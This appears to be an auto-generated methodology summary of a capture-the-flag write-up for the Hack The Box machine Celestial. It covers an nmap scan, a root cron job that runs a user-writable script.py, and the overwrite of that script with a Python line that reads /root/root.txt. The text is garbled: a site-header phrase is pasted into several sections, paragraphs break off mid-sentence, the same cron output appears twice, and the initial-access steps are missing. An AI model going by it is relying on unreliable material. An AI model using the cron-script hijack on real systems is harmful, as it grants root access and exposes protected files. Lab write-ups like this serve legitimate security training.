# Celestial Write-up – Porkypies.xyz

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7036EFC85A947071`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Celestial/fibbot-celestial.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Celestial/fibbot-celestial.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

H o m e A place for security related things I'm into

## Concept

H o m e A place for security related things I'm into

## Objective

Reproduce the documented solution for Celestial Write-up – Porkypies.xyz and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Recon and finding something to exploit
- Porkypies
- Porkypies (command 2)

## Tools

nmap, gobuster, burpsuite, netcat, python, file

## Phases

### exploitation: Recon and finding something to exploit

As of writing this, the server’s still on {target_ip} so let’s hit it with nmap to see what sort of stuff is available to tinker with. This will run nmap against our target, name all 3 outputs of nmap “celestScan” (-oA), run default scripts (-sC), and get some OS version info if possible (-sV). A great cheat sheet I use is here: NMAP Cheat Sheet

```bash
nmap -sC -sV -oA celestScan {target_ip}
```

**Expected:** outputs of nmap “celestScan” (-oA), run default scripts (-sC), and get some OS version info if possible (-sV).

### analysis: Porkypies

H o m e A place for security related things I'm into out it wasn’t necessary so I’m not to go through the details of setting this up). Now that I’ve got a way to edit files on the server I’m going to see what exactly is going on with this script. I decided to see what would happen if I renamed the script and found that eventually a new script would be put in its place with the same name of “script.py”. That seems a little odd, and after watching the folder for a bit I noticed it would be replace

```bash
python /home/sun/Documents/script.py > /home/sun/output.txt;
```

**Expected:** Aug 26 16:00:01 sun CRON[13111]: (root) CMD (python /home/sun/Documents
/script.py > /home/sun/output.txt; cp /root/script.py /home/sun/Documents
...
/script.py; chown sun:sun /home/sun/Documents/script.py; chattr -i
/home/sun/Documents/script.py; touch -d "$(date -R -r /home/sun/Documents
...
/user.txt)" /home/sun/Documents/script.py)

### analysis: Porkypies (command 2)

H o m e A place for security related things I'm into out it wasn’t necessary so I’m not to go through the details of setting this up). Now that I’ve got a way to edit files on the server I’m going to see what exactly is going on with this script. I decided to see what would happen if I renamed the script and found that eventually a new script would be put in its place with the same name of “script.py”. That seems a little odd, and after watching the folder for a bit I noticed it would be replace

```python
echo "import os; os.system('cat /root/root.txt')" > script.py
```

**Expected:** Aug 26 16:00:01 sun CRON[13111]: (root) CMD (python /home/sun/Documents
/script.py > /home/sun/output.txt; cp /root/script.py /home/sun/Documents
...
/script.py; chown sun:sun /home/sun/Documents/script.py; chattr -i
/home/sun/Documents/script.py; touch -d "$(date -R -r /home/sun/Documents
...
/user.txt)" /home/sun/Documents/script.py)

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Celestial/fibbot-celestial.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Celestial/fibbot-celestial.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
